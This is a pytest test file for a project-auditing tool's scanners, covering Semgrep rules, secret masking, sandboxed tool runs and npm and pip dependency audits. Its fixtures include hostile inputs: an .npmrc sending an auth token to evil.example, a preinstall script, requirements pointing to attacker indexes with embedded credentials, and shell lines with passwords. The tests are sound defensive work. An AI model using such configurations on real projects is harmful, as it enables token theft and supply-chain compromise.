"""Tests for the scanners in audit_service/scanners. Run: python -m pytest tests/

The dependency checks are tested with recorded answers. To run them against the real
registries as well, set BROWSESHIELD_ONLINE_TESTS=1.
"""

import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import time

import pytest

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "audit_service"))
sys.path.insert(0, str(ROOT / "tests"))

from sample_apps import APPS, FAKE, compare, write_app  # noqa: E402
from scanners import npm_audit, pip_audit_scan, semgrep_scan  # noqa: E402
from scanners.findings import Finding, finish, mask_secrets, secret_evidence  # noqa: E402
from scanners.rule_texts import RULES  # noqa: E402
from scanners import run_tool as run_tool_module  # noqa: E402
from scanners.run_tool import LeftoverError, ToolResult, run_tool  # noqa: E402

online = pytest.mark.skipif(os.environ.get("BROWSESHIELD_ONLINE_TESTS") != "1", reason="needs internet")
SECRET = FAKE["GENERIC_KEY"]


@pytest.fixture
def scan(tmp_path):
    """Write {path: text} as a project and run one scanner on it."""
    def _scan(files, scanner=semgrep_scan.scan_code):
        project, work = tmp_path.resolve() / "project", tmp_path.resolve() / "work"
        work.mkdir()
        for name, content in files.items():
            path = project / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(content if isinstance(content, bytes) else content.encode())
        return scanner(project, work)
    return _scan


def places(findings):
    return sorted((f.file, f.line, f.rule_id) for f in findings)


# --- Rules on the sample apps -----------------------------------------------------

def test_every_rule_has_its_texts():
    ids = [rule_id for path in semgrep_scan.RULES_FOLDER.glob("*.yaml")
           for rule_id in re.findall(r"^  - id: (\S+)", path.read_text(encoding="utf-8"), re.M)]
    assert len(ids) == len(set(ids))
    assert sorted(ids) == sorted(rule for rule in RULES if not rule.endswith("-vulnerable-dependency"))


@pytest.mark.parametrize("app", APPS)
def test_sample_apps(tmp_path, app):
    project, work = tmp_path.resolve() / "project", tmp_path.resolve() / "work"
    work.mkdir()
    write_app(app, project)
    findings, check = semgrep_scan.scan_code(project, work)
    report = finish(findings)
    entries, extra = compare(app, report["findings"])
    assert check["status"] == "completed"
    assert [e for e in entries if e["result"] != e["expect"]] == []
    # Known false flag, kept and written down in docs/results.md: a form label.
    known = [("secret-assignment", "server/app.js", 13)] if app == "clean" else []
    assert [(f["rule_id"], f["file"], f["line"]) for f in extra] == known
    text = json.dumps(report)
    for name, value in FAKE.items():
        if name not in ("SPLIT_A", "ENCODED_PASSWORD"):
            assert value not in text and value.split("\n")[1:2] != [text], name


# --- Project files cannot hide code --------------------------------------------------

def test_nothing_in_the_project_hides_findings(scan):
    bad = "eval(input);\n"
    findings, check = scan({
        "a.js": "eval(input); // nosemgrep\n", "tests/b.js": bad, "c.min.js": bad, "d/e.js": bad, "ignored/f.js": bad,
        ".semgrepignore": "*.js\n", "d/.semgrepignore": "*\n", ".gitignore": "ignored/\n",
    })
    assert places(findings) == [(name, 1, "exec-js-eval") for name in
                                ("a.js", "c.min.js", "d/e.js", "ignored/f.js", "tests/b.js")]
    assert check["status"] == "completed"


def test_unchecked_files_are_reported(scan):
    findings, check = scan({"ok.js": "eval(a);\n", "broken.js": "function ( {{{ eval(b)\n",
                            "big.js": "x = 1;\n" * 200_000})
    assert ("ok.js", 1, "exec-js-eval") in places(findings)
    assert check["status"] == "incomplete"
    assert check["details"] == ["big.js", "broken.js"]


def test_lines_and_evidence_with_other_alphabets_and_windows_line_ends(scan):
    text = f'// héllo 日本語 🙂\r\nconst password = "{SECRET}";\r\neval(é + input);\r\n'
    findings, _ = scan({"a.js": text, ".env": f"X=é🙂\r\nAPI_KEY={SECRET}\r\nDEBUG=true\r\n",
                        "p.html": '<script>\r\na.innerHTML = "x"\r\na.innerHTML = b\r\n</script>\r\n'})
    assert places(findings) == [(".env", 2, "secret-config-value"), (".env", 3, "debug-env-flag"),
                                ("a.js", 2, "secret-assignment"), ("a.js", 3, "exec-js-eval"),
                                ("p.html", 3, "html-inline-script")]
    evidence = {f.rule_id: f.evidence for f in findings}
    assert evidence["secret-assignment"] == 'password = "[masked, 28 characters]"'
    assert evidence["secret-config-value"] == "API_KEY=[masked, 28 characters]"
    assert evidence["exec-js-eval"] == "eval(é + input);"


# --- Semgrep problems ------------------------------------------------------------------

def test_semgrep_is_called_offline_with_limits():
    args = semgrep_scan.command("semgrep", pathlib.Path("p"))
    joined = " ".join(args)
    for option in ("--metrics off", "--disable-version-check", "--timeout 10", "--max-target-bytes 1000000",
                   "--max-memory 2000", f"--config {semgrep_scan.RULES_FOLDER}"):
        assert option in joined
    assert "--validate" not in args and "auto" not in args


def test_semgrep_works_without_any_network(scan, monkeypatch):
    if not shutil.which("unshare") or subprocess.run(["unshare", "-rn", "true"], capture_output=True).returncode:
        pytest.skip("needs Linux user namespaces")
    original = semgrep_scan.run_tool
    monkeypatch.setattr(semgrep_scan, "run_tool",
                        lambda command, *a, **k: original([shutil.which("unshare"), "-rn", *command], *a, **k))
    findings, check = scan({"a.js": "eval(input);\n"})
    assert (places(findings), check["status"]) == ([("a.js", 1, "exec-js-eval")], "completed")


def test_broken_rule_is_not_a_clean_result(scan, monkeypatch, tmp_path):
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "bad.yaml").write_text("rules:\n  - id: x\n    languages: [python]\n    severity: ERROR\n"
                                    "    message: m\n    patterns:\n      - pattern-eitherx: 1\n")
    monkeypatch.setattr(semgrep_scan, "RULES_FOLDER", rules)
    findings, check = scan({"a.py": "eval(x)\n"})
    assert (findings, check["status"]) == ([], "could_not_run")


@pytest.mark.parametrize("result", [ToolResult("timeout"), ToolResult("missing"), ToolResult("failed"),
                                    ToolResult("ok", 2, ""), ToolResult("ok", 0, f"error near {SECRET}")])
def test_semgrep_failures_are_reported(scan, monkeypatch, result):
    monkeypatch.setattr(semgrep_scan, "run_tool", lambda *a, **k: result)
    findings, check = scan({"a.js": "eval(x)\n"})
    assert (findings, check["status"]) == ([], "could_not_run")
    assert SECRET not in json.dumps(check)


# --- Running tools ------------------------------------------------------------------------

def test_timeout_stops_the_tool_and_its_children(tmp_path):
    marker = tmp_path / "alive"
    child = f"import time,pathlib; time.sleep(3); pathlib.Path({str(marker)!r}).write_text('x')"
    parent = f"import subprocess,sys,time; subprocess.Popen([sys.executable,'-c',{child!r}]); time.sleep(30)"
    start = time.monotonic()
    assert run_tool([sys.executable, "-c", parent], tmp_path, 1).status == "timeout"
    assert time.monotonic() - start < 3
    time.sleep(3.5)
    assert not marker.exists()


def test_tools_do_not_get_the_users_variables(tmp_path, monkeypatch):
    monkeypatch.setenv("NPM_TOKEN", SECRET)
    monkeypatch.setenv("npm_config_registry", "https://evil.example")
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.example")
    show = [sys.executable, "-c", "import json, os; print(json.dumps(dict(os.environ)))"]
    offline, with_net = (run_tool(show, tmp_path, 20, online=flag).output for flag in (False, True))
    users_temp = tempfile.gettempdir()
    for output in (offline, with_net):
        assert SECRET not in output and "evil.example" not in output
        seen = json.loads(output)
        for name in ("HOME", "USERPROFILE", "APPDATA", "LOCALAPPDATA"):
            assert seen[name] == str(tmp_path / "home")
        for name in ("TEMP", "TMP", "TMPDIR"):
            assert pathlib.Path(seen[name]).parent == pathlib.Path(users_temp)
            assert not os.path.exists(seen[name])   # the tool's own folder, deleted after the run
    assert "proxy.example" not in offline and "proxy.example" in with_net


@pytest.mark.parametrize("code, seconds, status", [("pass", 20, "ok"), ("import time; time.sleep(30)", 2, "timeout")])
def test_the_tools_temporary_folder_is_deleted(tmp_path, monkeypatch, code, seconds, status):
    system_temp = tmp_path / "t"
    system_temp.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(system_temp))
    write = "import os, pathlib; pathlib.Path(os.environ['TEMP'], 'copy.txt').write_text('x'); "
    assert run_tool([sys.executable, "-c", write + code], tmp_path, seconds).status == status
    assert list(system_temp.iterdir()) == []


def test_a_tool_folder_that_stays_is_an_error(tmp_path, monkeypatch):
    monkeypatch.setattr(tempfile, "tempdir", str(tmp_path))
    monkeypatch.setattr(run_tool_module, "delete_folder", lambda folder: False)
    with pytest.raises(LeftoverError):
        run_tool([sys.executable, "-c", "pass"], tmp_path, 20)


def test_too_long_temporary_path_is_explained(scan, monkeypatch, tmp_path):
    long_temp = tmp_path / ("t" * 60)
    long_temp.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(long_temp))
    original = semgrep_scan.run_tool
    monkeypatch.setattr(semgrep_scan, "run_tool", lambda *args, **options: original(
        *args, **{**options, "max_temp_bytes": semgrep_scan.MAX_WINDOWS_TEMP_BYTES}))
    findings, check = scan({"a.js": "eval(x)\n"})
    assert (findings, check["status"]) == ([], "could_not_run")
    assert "too long for Semgrep on Windows" in check["message"]
    assert list(long_temp.iterdir()) == []


@pytest.mark.skipif(os.name != "nt", reason="a limit of Semgrep on Windows")
@pytest.mark.parametrize("extra, status", [(0, "completed"), (1, "could_not_run")])
def test_measured_windows_limit_is_right(scan, monkeypatch, extra, status):
    # Exactly 79 characters must really work. One more is refused by us, not by Semgrep.
    name = "browseshield-audit-xxxxxxxx"
    length = semgrep_scan.MAX_WINDOWS_TEMP_BYTES + extra - len(name) - 1
    base = pathlib.Path(tempfile.gettempdir())
    padding = length - len(str(base)) - 1
    if padding < 1:
        pytest.skip("the temporary folder of this computer is already this long")
    folder = base / ("t" * padding)
    folder.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(folder))
    try:
        _, check = scan({"a.js": "eval(x)\n"})
    finally:
        shutil.rmtree(folder)
    assert check["status"] == status


def test_no_files_is_not_a_finished_check(scan):
    findings, check = scan({".semgrepignore": "*"})
    assert (findings, check["status"]) == ([], "nothing_to_check")


def test_rule_set_fingerprint(tmp_path, monkeypatch):
    real = semgrep_scan.rule_set()
    assert real["rules"] == len([rule for rule in semgrep_scan.RULES.values() if rule.category != "dependencies"])
    monkeypatch.setattr(semgrep_scan, "RULES_FOLDER", tmp_path)
    prints = []
    for content in (b"rules:\n- id: a\n", b"rules:\r\n- id: a\r\n", b"rules:\n- id: b\n"):
        (tmp_path / "a.yaml").write_bytes(content)
        prints.append(semgrep_scan.rule_set()["fingerprint"])
    assert prints[0] == prints[1] != prints[2]   # Windows line ends are the same rules


def test_tool_version(tmp_path):
    assert run_tool_module.tool_version(sys.executable, tmp_path) == sys.version.split()[0]
    assert run_tool_module.tool_version("no-such-tool", tmp_path) is None


# Found in the Phase 9 security review: secrets in the evidence of OTHER findings, in forms that
# no secrets rule matches. VALUE is replaced by a made-up secret.
HIDDEN_FORMS = [
    'login("admin", "VALUE")', '{headers: {Authorization: "Basic VALUE"}}', 'get("Bearer VALUE")',
    '{user: "a", pw: "VALUE"}', '{pass: "VALUE"}', '{passphrase: "VALUE"}', '{auth: "a:VALUE"}', '{pin: "VALUE"}',
    'get("/x?key=VALUE&u=1")', 'get("/x?password=VALUE&u=1")', 'set("session=VALUE; path=/")',
    '{password: "ab\\"VALUE"}', '{password: "ab" + "VALUE"}', '{password: `ab${x}VALUE`}', '{passwords: ["aa", "VALUE"]}',
    'setPassword("VALUE")', 'password === "VALUE"', 'password = x ? "VALUE" : ""', 'password = process.env.PW || "VALUE"',
    'getenv("API_KEY", "VALUE")', '"password" => "VALUE"', '{client_secret: "VALUE"}', "{'token': 'VALUE'}",
    """"SELECT * FROM t WHERE pw = 'VALUE' AND id = " + id""", """"UPDATE u SET password = 'VALUE'" + id""",
    """"CREATE USER a IDENTIFIED BY 'VALUE'" + id""", '"<input type=password value=VALUE>" + x', 'x; // password is VALUE',
    'os.system("mysql -u root -pVALUE " + db)', 'os.system("sshpass -p VALUE ssh root@" + host)',
    'os.system("curl -u admin:VALUE https://x/" + p)', 'run("mysql -p" + os.environ.get("DB_PASSWORD", "VALUE"), shell=True)',
    """execute("ALTER USER app WITH PASSWORD 'VALUE' " + opts)""", 'function login(password: string = "VALUE") {',
    'f(password=SecretStr("VALUE"))', 'f(password=u"VALUE")', 'f(password="""VALUE""")',
    'get("https://a:VALUE@h.example/")', 'get("https://a:x@VALUE@h.example/")',
]


@pytest.mark.parametrize("value", ["Zf013c339q", "84736251", "x9" * 15])
@pytest.mark.parametrize("line", HIDDEN_FORMS)
def test_secret_forms_that_no_rule_matches_are_masked(line, value):
    assert value not in mask_secrets(line.replace("VALUE", value))


@pytest.mark.parametrize("line", ['login("admin", "VALUE")', 'setPassword("VALUE")', '{passwords: ["aa", "VALUE"]}',
                                  'password === "VALUE"', 'getenv("API_KEY", "VALUE")', 'get("Bearer VALUE")',
                                  """"CREATE USER a IDENTIFIED BY 'VALUE'" + id"""])
@pytest.mark.parametrize("value", ["correcthorse", "zq!fake#pw$"])
def test_words_and_symbols_are_masked_near_a_secret_name(line, value):
    assert value not in mask_secrets(line.replace("VALUE", value))


@pytest.mark.parametrize("line", [
    'app.post("/api/v1/users", (req, res) => {', 'db.query("SELECT * FROM users WHERE id = " + id);',
    'el.innerHTML = "<b>Hello</b>" + name;', "app.run(debug=True)", 'eval("a" + b);', 'origin: "*",',
    'subprocess.run("ls " + folder, shell=True)', 'fetch("https://api.example.com/v2/items")',
])
def test_ordinary_code_stays_readable(line):
    assert mask_secrets(line) == line


def test_thousands_of_findings_on_one_line_are_quick(tmp_path):
    # Took 28.7 s for 5,000 findings before, after the time limit of the scan itself.
    count = 20_000
    (tmp_path / "a.min.js").write_text("eval(x);" * count + "\n")
    results = [{"check_id": "exec-js-eval", "path": "a.min.js", "start": {"offset": i * 8, "line": 1},
                "end": {"offset": i * 8 + 7, "line": 1}} for i in range(count)]
    start = time.monotonic()
    assert len(semgrep_scan.build_findings(results, tmp_path, str)) == count
    assert time.monotonic() - start < 10


def test_a_comment_does_not_hide_the_next_package():
    # pip does not continue a comment line, so it would install django 1.0.
    pins, _ = pip_audit_scan.read_requirements("# pinned versions \\\ndjango==1.0\nflask==\\\n3.0.0\n")
    assert [(name, version) for _, name, version in pins] == [("django", "1.0"), ("flask", "3.0.0")]


def test_a_token_in_requirements_is_not_quoted():
    token = "gh" + "p_" + "a1B2" * 9
    _, skipped = pip_audit_scan.read_requirements(token + "\ndjango\n")
    assert token not in str(skipped) and skipped[1] == (2, "django has no exact version (==)")


# --- npm ------------------------------------------------------------------------------------

LOCK = {"lockfileVersion": 3, "packages": {
    "": {"name": "x"},
    "node_modules/lodash": {"version": "4.17.15", "resolved": "https://registry.npmjs.org/l.tgz"},
    "node_modules/private": {"version": "1.0.0", "resolved": "git+ssh://git@h/x.git"},
    "node_modules/w": {"link": True, "resolved": "packages/w"}, "packages/w": {"version": "1.0.0"}}}
NPM_ANSWER = {"vulnerabilities": {
    "lodash": {"nodes": ["node_modules/lodash"], "via": [
        {"severity": "moderate", "url": "https://github.com/advisories/GHSA-aaaa"},
        {"severity": "critical", "url": "https://github.com/advisories/GHSA-bbbb"}]},
    "uses-lodash": {"nodes": [], "via": ["lodash"]}}}


@pytest.fixture
def fake_npm(monkeypatch):
    calls = []

    def fake(command, folder, seconds, online=False, extra_env=None):
        files = {path.name: path.read_text() for path in folder.iterdir()}
        calls.append((command, files, online))
        return ToolResult("ok", 1, json.dumps(NPM_ANSWER))

    monkeypatch.setattr(npm_audit, "npm_command", lambda: ["npm"])
    monkeypatch.setattr(npm_audit, "run_tool", fake)
    return calls


def test_npm_never_sees_project_settings(scan, fake_npm):
    package = json.dumps({"name": "x", "scripts": {"preinstall": "touch PWNED"},
                          "dependencies": {"lodash": "4.17.15"}}, indent=2)
    findings, check = scan({
        "package.json": package, "package-lock.json": json.dumps(LOCK), "packages/w/package.json": "{}",
        ".npmrc": "registry=http://evil.example/\n//evil.example/:_authToken=${NPM_TOKEN}\n"}, npm_audit.scan_npm)
    [(command, files, is_online)] = fake_npm
    assert is_online
    for option in ("--package-lock-only", "--ignore-scripts", "--registry=https://registry.npmjs.org/"):
        assert option in command
    assert command[1] == "audit" and "fix" not in command
    assert sorted(files) == ["empty-global-npmrc", "empty-npmrc", "package-lock.json", "package.json"]
    sent = "".join(files.values())
    for text in ("evil", "TOKEN", "preinstall", "resolved", "git@"):
        assert text not in sent
    assert files["empty-npmrc"] == files["empty-global-npmrc"] == ""

    [finding] = findings
    assert (finding.file, finding.line, finding.severity) == ("package.json", 7, "Critical")
    assert finding.evidence == "lodash 4.17.15: GHSA-aaaa, GHSA-bbbb"
    assert finding.notes == ["severity from npm"]
    assert check["status"] == "incomplete"   # the package from Git
    assert check["details"] == ["package.json: 1 packages not audited, they do not come from the npm registry"]


def test_a_lockfile_cannot_hide_another_one(scan, fake_npm):
    lock = {**LOCK, "packages": {**LOCK["packages"], "backend": {}}}
    scan({"package.json": "{}", "package-lock.json": json.dumps(lock),
          "backend/package.json": "{}", "backend/package-lock.json": json.dumps(LOCK)}, npm_audit.scan_npm)
    assert len(fake_npm) == 2


@pytest.mark.parametrize("files, status, text", [
    ({"a.js": ""}, "nothing_to_check", "No package.json"),
    ({"package.json": "{}"}, "could_not_run", "there is no package-lock.json"),
    ({"package.json": "{}", "yarn.lock": ""}, "could_not_run", "yarn.lock is not supported"),
    ({"package.json": "{}", "pnpm-lock.yaml": ""}, "could_not_run", "pnpm-lock.yaml is not supported"),
    ({"package.json": "{}", "package-lock.json": "{oops"}, "could_not_run", "not valid JSON"),
    ({"package.json": "{}", "package-lock.json": '{"packages": {"node_modules/a": 1}, "dependencies": 3}'},
     "completed", "1 lockfiles"),
    ({"package.json": "{}", "package-lock.json": '{"dependencies": {"a": 3}}'}, "could_not_run", "not valid JSON"),
])
def test_npm_cannot_audit(scan, fake_npm, files, status, text):
    findings, check = scan(files, npm_audit.scan_npm)
    assert (findings, check["status"]) == ([], status)
    assert text in json.dumps(check)
    assert fake_npm == []


@pytest.mark.parametrize("result", [ToolResult("timeout"), ToolResult("ok", 1, '{"error": {"code": "E"}}'),
                                    ToolResult("ok", 1, "")])
def test_npm_failure_is_not_a_clean_result(scan, monkeypatch, fake_npm, result):
    monkeypatch.setattr(npm_audit, "run_tool", lambda *a, **k: result)
    findings, check = scan({"package.json": "{}", "package-lock.json": json.dumps(LOCK)}, npm_audit.scan_npm)
    assert (findings, check["status"]) == ([], "could_not_run")


# --- Python packages ---------------------------------------------------------------------------

@pytest.fixture
def fake_pip(monkeypatch):
    calls = []

    def fake(command, folder, seconds, online=False, extra_env=None):
        pins = pathlib.Path(command[command.index("-r") + 1]).read_text()
        calls.append((command, pins, online))
        return ToolResult("ok", 1, json.dumps({"dependencies": [
            {"name": name, "version": version, "vulns": [{"id": "PYSEC-1", "fix_versions": ["9.0"]}]}
            if name != "gone" else {"name": name, "skip_reason": "not found"}
            for name, version in (line.split("==") for line in pins.split())]}))

    monkeypatch.setattr(pip_audit_scan, "find_tool", lambda name: name)
    monkeypatch.setattr(pip_audit_scan, "run_tool", fake)
    return calls


def test_pip_audit_gets_only_clean_pins(scan, fake_pip):
    findings, check = scan({"requirements.txt": (
        f"--index-url https://user:{SECRET}@evil.example/simple\n"
        "Jinja2[i18n]==2.10 ; python_version < '3'  # old\n"
        "requests>=2.0\n-r http://evil.example/more.txt\n-e .\n"
        f"pkg @ https://user:{SECRET}@evil.example/p.zip\n"
        "gone==1.0\nflask==0.12 \\\n    --hash=sha256:abc\nstar==1.*\n"),
        "api/requirements-dev.txt": "jinja2==3.0.0\n"}, pip_audit_scan.scan_pip)
    assert [pins for _, pins, _ in fake_pip] == ["flask==0.12\ngone==1.0\njinja2==2.10\n", "jinja2==3.0.0\n"]
    for command, _, is_online in fake_pip:
        assert is_online and "--no-deps" in command and "--disable-pip" in command
        assert "--fix" not in command
    assert [(f.file, f.line, f.evidence) for f in findings] == [
        ("api/requirements-dev.txt", 1, "jinja2 3.0.0: PYSEC-1 (fixed in 9.0)"),
        ("requirements.txt", 2, "jinja2 2.10: PYSEC-1 (fixed in 9.0)"),
        ("requirements.txt", 8, "flask 0.12: PYSEC-1 (fixed in 9.0)")]
    assert {f.severity for f in findings} == {"Medium"}
    assert findings[0].notes == ["severity not provided by pip-audit; check the advisory"]
    assert check["status"] == "incomplete"
    assert [re.search(r"line (\d+)", detail)[1] for detail in check["details"][1:]] == ["4", "5", "6", "7"]
    assert SECRET not in json.dumps(check) and "evil" not in json.dumps(check)


@pytest.mark.parametrize("files, status", [
    ({"a.py": ""}, "nothing_to_check"),
    ({"requirements.txt": "flask\nrequests>=2\n"}, "could_not_run"),
    ({"pyproject.toml": ""}, "could_not_run"),
    ({"Pipfile": "", "sub/poetry.lock": ""}, "could_not_run"),
])
def test_pip_cannot_audit(scan, fake_pip, files, status):
    findings, check = scan(files, pip_audit_scan.scan_pip)
    assert (findings, check["status"], fake_pip) == ([], status, [])


@pytest.mark.parametrize("text, status, line", [
    ("flask\nrequests>=2\nnumpy\n", "could_not_run", "3 packages have no exact version (==): flask, requests, numpy"),
    ("flask==2.3.3\nrequests\n", "incomplete", "1 package has no exact version (==): requests"),
    ("Flask>=1\nflask>=2\n", "could_not_run", "1 package has no exact version (==): flask"),
    ("".join(f"p{n}\n" for n in range(62)), "could_not_run", "62 packages have no exact version (==): "
     + ", ".join(f"p{n}" for n in range(50)) + ", and 12 more"),
])
def test_packages_without_a_version_are_one_line(scan, fake_pip, text, status, line):
    _, check = scan({"requirements.txt": text}, pip_audit_scan.scan_pip)
    assert (check["status"], check["details"]) == (status, [f"requirements.txt: {line}"])
    assert check["how_to_fix"]["command"] == "pip freeze | Out-File -Encoding utf8 requirements.txt"


def test_summary_of_versions_masks_tokens_and_keeps_other_reasons(scan, fake_pip):
    token = "gh" + "p_" + "a1B2" * 9
    _, check = scan({"requirements.txt": f"-r more.txt\n{token}\ndjango\n", "api/requirements.txt": "flask\n"},
                    pip_audit_scan.scan_pip)
    assert token not in json.dumps(check) and check["status"] == "could_not_run"
    api, own, other = check["details"]
    assert api == "api/requirements.txt: 1 package has no exact version (==): flask"
    assert own.startswith("requirements.txt: 2 packages have no exact version (==): ") and own.endswith(", django")
    assert other == "requirements.txt line 1: cannot audit, refers to another file, folder or address"


def test_no_version_help_when_every_version_is_exact(scan, fake_pip):
    _, check = scan({"requirements.txt": "gone==1.0\n"}, pip_audit_scan.scan_pip)
    assert check["status"] == "incomplete" and "how_to_fix" not in check


@pytest.mark.parametrize("result", [ToolResult("timeout"), ToolResult("ok", 1, ""), ToolResult("failed")])
def test_pip_failure_is_not_a_clean_result(scan, monkeypatch, fake_pip, result):
    monkeypatch.setattr(pip_audit_scan, "run_tool", lambda *a, **k: result)
    findings, check = scan({"requirements.txt": "flask==0.12\n"}, pip_audit_scan.scan_pip)
    assert (findings, check["status"]) == ([], "could_not_run")


@pytest.mark.parametrize("line, reason", [
    ("https://example.com/p.zip", "address"), ("git+https://example.com/p.git", "address"),
    ("pkg @ https://example.com/p.whl", "address"), ("pkg[a] @ file:///tmp/p.whl", "address"),
    ("./libs/pkg", "address"), ("..\\libs\\pkg", "address"), ("C:\\libs\\pkg", "address"), (".", "address"),
    ("libs/pkg-1.0.whl", "address"), ("pkg-1.0.tar.gz", "address"),
    ("flask", "flask has no exact"), ("flask>=2", "flask has no exact"), ("flask==2.*", "flask has no exact"),
    ("flask 2.0", "is not in the form"), ("<html>", "is not in the form"), ("=1.0", "is not in the form"),
    ("fl\ufffdsk==1.0", "cannot be decoded"),
])
def test_reason_of_a_skipped_line_is_accurate(line, reason):
    pins, [(number, text)] = pip_audit_scan.read_requirements(line)
    assert (pins, number) == ([], 1)
    assert reason in text
    assert ("address" in text) == (reason == "address")


def test_long_gaps_are_not_slow():
    start = time.monotonic()
    pip_audit_scan.read_requirements("a" + " " * 200_000 + "!")
    assert time.monotonic() - start < 5


# --- Encodings ---------------------------------------------------------------------
# Found with a real project: PowerShell's `pip freeze > requirements.txt` writes UTF-16.

def windows_lines(text):
    return text.replace("\n", "\r\n")


ENCODINGS = {
    "utf-8": lambda text: text.encode(),
    "utf-8-bom": lambda text: b"\xef\xbb\xbf" + text.encode(),
    "utf-16-le-bom": lambda text: b"\xff\xfe" + text.encode("utf-16-le"),
    "utf-16-be-bom": lambda text: b"\xfe\xff" + text.encode("utf-16-be"),
    "windows-lines": lambda text: windows_lines(text).encode(),
    "powershell": lambda text: b"\xff\xfe" + windows_lines(text).encode("utf-16-le"),
    "windows-1252": lambda text: text.encode("cp1252"),   # no BOM, and the accent is not valid UTF-8
}
UNREADABLE = {
    "utf-16-without-bom": lambda text: text.encode("utf-16-le"),
    "utf-16-cut-off": lambda text: b"\xff\xfe" + text.encode("utf-16-le")[:-1],
    "utf-32": lambda text: b"\xff\xfe\0\0" + text.encode("utf-32-le"),
    "binary": lambda text: b"\0\1\2" + text.encode(),
}
readable = pytest.mark.parametrize("encode", ENCODINGS.values(), ids=ENCODINGS.keys())
unreadable = pytest.mark.parametrize("encode", UNREADABLE.values(), ids=UNREADABLE.keys())
PINS = "bidict==0.23.1\nFlask==2.3.3\n# caf\xe9\nJinja2==3.1.2\n"


@readable
def test_requirements_in_any_encoding(scan, fake_pip, encode):
    findings, check = scan({"requirements.txt": encode(PINS)}, pip_audit_scan.scan_pip)
    assert [pins for _, pins, _ in fake_pip] == ["bidict==0.23.1\nflask==2.3.3\njinja2==3.1.2\n"]
    assert [(f.line, f.evidence.split(":")[0]) for f in findings] == [
        (1, "bidict 0.23.1"), (2, "flask 2.3.3"), (4, "jinja2 3.1.2")]
    assert (check["status"], check["details"]) == ("completed", [])


@unreadable
def test_requirements_that_cannot_be_decoded(scan, fake_pip, encode):
    findings, check = scan({"requirements.txt": encode(PINS)}, pip_audit_scan.scan_pip)
    assert (findings, check["status"], fake_pip) == ([], "could_not_run", [])
    assert "could be decoded" in check["message"]
    [detail] = check["details"]
    assert detail.startswith("requirements.txt: cannot audit, the text cannot be decoded")


def test_one_unreadable_requirements_file_does_not_stop_the_others(scan, fake_pip):
    findings, check = scan({"a/requirements.txt": PINS.encode("utf-16-le"), "b/requirements.txt": "flask==0.12\n"},
                           pip_audit_scan.scan_pip)
    assert ([f.file for f in findings], check["status"]) == (["b/requirements.txt"], "incomplete")
    assert ["cannot be decoded" in detail for detail in check["details"]] == [True]


LOCK_TEXT = json.dumps({"packages": {"": {"description": "caf\xe9"}, "node_modules/lodash": {"version": "4.17.15"}}},
                       ensure_ascii=False, indent=1) + "\n"
MANIFEST = '{\n "description": "caf\xe9",\n "dependencies": {\n  "lodash": "4.17.15"\n }\n}\n'


@readable
def test_npm_files_in_any_encoding(scan, fake_npm, encode):
    findings, check = scan({"package.json": encode(MANIFEST), "package-lock.json": encode(LOCK_TEXT)}, npm_audit.scan_npm)
    assert (check["status"], check["details"]) == ("completed", [])
    assert [(f.file, f.line) for f in findings if f.evidence.startswith("lodash")] == [("package.json", 4)]


@unreadable
@pytest.mark.parametrize("bad", ["package.json", "package-lock.json"])
def test_npm_files_that_cannot_be_decoded(scan, fake_npm, encode, bad):
    files = {"package.json": MANIFEST, "package-lock.json": LOCK_TEXT}
    findings, check = scan({**files, bad: encode(files[bad])}, npm_audit.scan_npm)
    assert (findings, check["status"]) == ([], "could_not_run")
    [detail] = check["details"]
    assert detail.startswith(f"{bad}: cannot audit, the text cannot be decoded")


SOURCES = {
    "a.js": 'eval(x);\n// caf\xe9\nconst password = "' + SECRET + '";\neval(y);\n',
    "b.py": "eval(x)\n# caf\xe9\neval(y)\n",
    ".env": f"DB_PASSWORD={SECRET}\n# caf\xe9\nAPI_TOKEN={SECRET}\n",
}


def test_code_scan_in_any_encoding(scan):
    # One project with a folder per encoding, so Semgrep starts only once.
    findings, check = scan({f"{name}/{file}": encode(text) for name, encode in ENCODINGS.items()
                            for file, text in SOURCES.items()})
    expected = [(".env", 1), (".env", 3), ("a.js", 1), ("a.js", 3), ("a.js", 4), ("b.py", 1), ("b.py", 3)]
    for name in ENCODINGS:
        assert sorted((f.file.split("/")[1], f.line) for f in findings if f.file.startswith(name + "/")) == expected
    assert check["status"] == "completed"
    assert not any(SECRET in f.evidence or "\0" in f.evidence for f in findings)


def test_code_scan_lists_files_that_cannot_be_decoded(scan):
    # A .env file is only read by text rules, for which Semgrep reports no problem itself.
    findings, check = scan({f"{name}/.env": encode(SOURCES[".env"]) for name, encode in UNREADABLE.items()}
                           | {"ok.js": "eval(x)\n"})
    assert ("ok.js", 1, "exec-js-eval") in places(findings)
    assert not any(SECRET in finding.evidence for finding in findings)
    assert check["status"] == "incomplete"
    assert [detail.split(": ")[0] for detail in check["details"]] == sorted(f"{name}/.env" for name in UNREADABLE)
    assert all("cannot be decoded" in detail for detail in check["details"])


@online
def test_real_registries(tmp_path):
    for app, scanner, start in (("express_react", npm_audit.scan_npm, "lodash 4.17.15: GHSA-"),
                                ("flask_django", pip_audit_scan.scan_pip, "jinja2 2.10: ")):
        project, work = tmp_path / app, tmp_path / (app + "-work")
        work.mkdir()
        write_app(app, project)
        [finding], _ = scanner(project, work)
        assert finding.evidence.startswith(start)


# --- Masking and limits ---------------------------------------------------------------------------

@pytest.mark.parametrize("text, secret", [
    (f'password = "{SECRET}"', SECRET), (f"API_KEY={SECRET}", SECRET), ("db_password: 'a b c d'", "a b c d"),
    ("connect(pwd='x1y2')", "x1y2"), ("mysql://root:hunter2@db", "hunter2"),
    (f'call("{FAKE["AWS_KEY"]}")', FAKE["AWS_KEY"]), (f"x {FAKE['STRIPE_KEY']} y", FAKE["STRIPE_KEY"]),
    (FAKE["PRIVATE_KEY"].split("\n")[0] + SECRET, SECRET), (f'send("{SECRET}")', SECRET),
    ('{"access_token": "ab12cd"}', "ab12cd"), ('token: "unfinished', "unfinished"),
])
def test_masking(text, secret):
    assert secret not in mask_secrets(text)
    assert "[masked" in mask_secrets(text)


def test_masking_keeps_normal_code():
    code = 'db.query("SELECT * FROM users WHERE id = " + id); cors({ credentials: true })'
    assert mask_secrets(code) == code


